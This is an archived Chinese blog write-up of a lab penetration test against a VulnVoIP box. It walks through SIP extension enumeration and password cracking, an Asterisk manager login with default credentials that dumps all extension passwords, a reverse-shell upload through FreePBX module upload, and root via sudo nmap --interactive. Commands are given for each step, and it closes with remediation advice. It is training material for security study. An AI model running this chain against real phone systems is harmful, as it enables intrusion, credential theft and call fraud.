---
title: VulnVoIP 靶场渗透测试报告（SIP 与 Asterisk 管理面）
author: MosHSasA
blog_name: MosHSasA_Blog
blog_url: https://moshsasa.github.io/
source_url: https://moshsasa.github.io/2026/10/22/VulnVoIP%E9%9D%B6%E5%9C%BA
published_at: '2026-10-22'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: ☎️不走 Web 面：SIP 分机枚举 + Asterisk 5038 默认口令泄露全部分机口令 → FreePBX 模块上传 getshell → sudo nmap 提权
license: 版权归原作者所有
content_hash: sha256:8032459f8d7cce30c475286a66a91ab229d655edb983a86393db278d1c5de43b
---

> **原文标题**：VulnVoIP 靶场渗透测试报告（SIP 与 Asterisk 管理面）
> **作者 / 博客**：MosHSasA（[MosHSasA_Blog](https://moshsasa.github.io/)）
> **原文链接**：<https://moshsasa.github.io/2026/10/22/VulnVoIP%E9%9D%B6%E5%9C%BA>
> **发布日期**：2026-10-22 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 本文为自建靶场环境（Kali 192.168.11.128 → VulnVoIP 靶机 192.168.11.143）的练习记录，非真实业务系统。
>
> **执行摘要**：目标开放 80（FreePBX Web）与 5038（Asterisk Call Manager）。先用 svmap / svwar / svcrack 做 SIP 资产识别、分机枚举与弱口令爆破，再以 Asterisk 管理接口默认口令 `admin/amp111` 登录 5038，用 `sip show users` 拿到全部分机口令；随后进入 FreePBX 后台，利用模块上传（仅允许 `.tgz`）上传打包后的反弹 shell 取得 shell；最后通过 sudo 配置错误（`nmap` 免密）提权到 root。
>
> **结论**：这条链说明”资产测绘不等于只扫网站”——PBX、摄像头、打印机这类非 Web 面常带默认口令，一旦暴露就是现成入口。

# 信息收集

## 靶机IP

- 靶机的IP为192.168.11.143。

```bash
sudo arp-scan -l
```

![image\.png](./images/01.webp)

## 端口扫描

- 扫下端口，80是开的，还有一个5038但服务nmap无法知道。

```bash
nmap -p- 192.168.11.143
```

![image\.png](./images/02.webp)

- 既然无法指导服务，我们就专门扫一下5038这个端口。

```bash
nmap -A -n -p 5038 192.168.11.143
```

![image\.png](./images/03.webp)

- 上述扫描结果可以看出，5038/tcp 提供 Asterisk Call Manager 1.1。

## VoIP（网络电话）

- VoIP（Voice over Internet Protocol）是一种在IP网络上使用IP协议以数据包的方式传输语音的技术。它允许用户通过因特网、企业内部互连网或局域网实现语音通信。在VoIP网络中，语音信号被数字化、压缩并转换成IP包，然后在IP网络中传输。VoIP信令协议负责建立和取消呼叫，传输用于定位用户及协商能力所需的信息。这项技术的主要优势包括低成本、数据、语音和视频在同一网络上的集成，以及集中式网络上的新服务和对终端用户的简化管理。

## **svmap（工具）**

- svmap 工具是一款专门用于审计 VoIP（网络电话） 系统的安全扫描工具。它的核心任务是识别网络中存在的 SIP（会话初始协议）服务器，而SIP正是构建大多数VoIP服务（如IP电话、视频会议）的基础通信协议。
- svmap工具扫一下目标IP。

```bash
svmap 192.168.11.143
```

![image\.png](./images/04.webp)

## svwar

- svwar是 SIPVicious 工具套件中的一个重要组件，专门用于对基于 SIP（会话初始协议） 的 VoIP 系统进行安全审计。它的核心功能是枚举（发现）PBX（电话交换机系统）上有效的分机号。

```
-D 使用默认的扩展号去做扫描, 可使用 -e 参数自行指定.
-m用于指定 svwar​ 工具在枚举 SIP 分机号时使用的 SIP 请求方法。这个参数允许你根据目标系统的特性，选择最合适的探测方式。

INVITE   --  为一个新会话发起的信息
ACK      --  邀请应答
BYE      --  关闭一个存在的会话
CANCEL   --  取消所有队列中的请求
OPTIONS  --  确定服务容量
REGISTER --  SIP地点注册
```

```bash
svwar -D -m INVITE 192.168.11.143
```

![image\.png](./images/05.webp)

## svcrack

- 对枚举出的分机号进行在线密码破解。
- 爆破用户密码，`2000/password123`。

```bash
svcrack -u 2000 -d rockyou.txt 192.168.11.143
```

![image\.png](./images/06.webp)

# 渗透阶段

- 之前扫描出来的5038端口就是Asterisk Call Manager服务，它的默认管理口令为：`admin/amp111`。telnet远程连接一下。

```bash
telnet 192.168.11.143 5038

action: login
username: admin
secret: amp111
```

## Telnet构造查询指令

- 使用 Telnet 构造查询指令是进行网络服务调试和测试的一项实用技能。它的核心在于手动模拟客户端与服务器之间的原始网络通信。
- 刚刚使用了一个预设的 `action: login`命令，尝试了用户名 `admin` 和密码 `amp111`，成功获得了 `Response: Success` 和 `Authentication accepted` 的响应。这是一个关键突破，意味使用了正确的（很可能是默认或弱）凭据，获得了该系统的管理权限。
- 登陆后，使用 `sip show users` 命令。这个命令列出了Asterisk系统中所有SIP用户的核心机密信息，包括：

  - 分机号/用户名 (如 `100`, `101`, `2000`)
  - 明文或哈希后的密码 (如 `s3cur3`, `letmein123`, `password123`)
  - 这些是进行SIP注册攻击、语音钓鱼(Vishing)、或拨打非法长途电话的直接凭据。

```bash
action: command
command: sip show users
```

![image\.png](./images/07.webp)

- 进一步使用 **`voicemailuserslist`** 命令。这枚举了语音信箱用户的配置详情，例如：

  - 语音信箱号码 (`2000`) 对应实体 (`Support`)。
  - 设置参数（如最大消息长度、是否可以审查消息等）。这些信息可用于后续的语音信箱滥用或社会工程学攻击。

```bash
action: voicemailuserslist
```

![image\.png](./images/08.webp)

## 下载X-Lite

- 拿到网页后台账号密码：`support:securesupport123`。

## RCE

- 进入到管理页面在`/admin/config.php?display=modules&type=tool&extdisplay=upload`页面下可以进行文件上传，但是它限制了格式，只能用`tgz`或者`tar.gz`格式的文件。

![image\.png](./images/09.webp)

- 这两个文件格式是linux系统压缩文件的格式，所以用指令将写好的反弹shell放在文件夹中打包（命名格式是网站要求的，不按照这个格式会报错）。

```bash
tar -czvf shell-1.0.tgz shell
```

![image\.png](./images/10.webp)

- 上传成功。

![image\.png](./images/11.webp)

- 现在不知道文件上传到了哪里，所以扫描一下目录。

```bash
dirb http://192.168.11.143/admin/
```

![image\.png](./images/12.webp)

- 发现上传的文件就在`/admin/modules/`目录下。

![image\.png](./images/13.webp)

![image\.png](./images/14.webp)

- kali开启监听后打开反弹shell。

```bash
nc -lvnp 9999
```

![image\.png](./images/15.webp)

# 提权阶段

- python升级为交互式终端。

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

![image\.png](./images/16.webp)

- 查看用户权限：`sudo -l` 显示 `nmap` 与 `yum` 可免密执行（NOPASSWD），属于典型的 sudo 授权过宽。

```bash
sudo -l
```

![image\.png](./images/17.webp)

- 使用 nmap 交互模式提权（`--interactive` 在较新版本 nmap 中已被移除，这台靶机是旧版本环境）。

```bash
sudo nmap --interactive
```

![image\.png](./images/18.webp)

- 模拟shell会话环境，`!`用来告诉nmap这是一个系统命令。

```bash
!sh
```

![image\.png](./images/19.webp)

- 提权成功。

```bash
id
```

![image\.png](./images/20.webp)

# 总结与修复建议

**根因**

1. Asterisk 管理接口（5038）使用默认口令 `admin/amp111`，且直接对业务网开放；
2. SIP 分机号可被枚举，分机口令为弱口令，可被在线爆破；
3. FreePBX 模块上传只校验压缩包后缀、不校验包内容，解压后的 PHP 文件落在 `/admin/modules/` 且可被直接访问执行；
4. `sudo` 允许普通用户免密执行 `nmap` / `yum`，等于变相给出 root（旧版 nmap 的 `--interactive` 能逃逸出 shell）。

**修复**

- 5038 / 5060 / 5080 等管理与信令端口不对公网开放，改强口令并启用来源 ACL；
- 分机口令强制复杂度 + 登录失败锁定，关闭分机枚举；
- 模块上传校验包内容与签名，上传目录禁止脚本执行，解压产物不可被 Web 直接访问；
- 收紧 sudoers：禁止免密执行 `nmap`、`yum` 等可逃逸命令（根因是授权过宽，不只是 nmap 版本问题）。
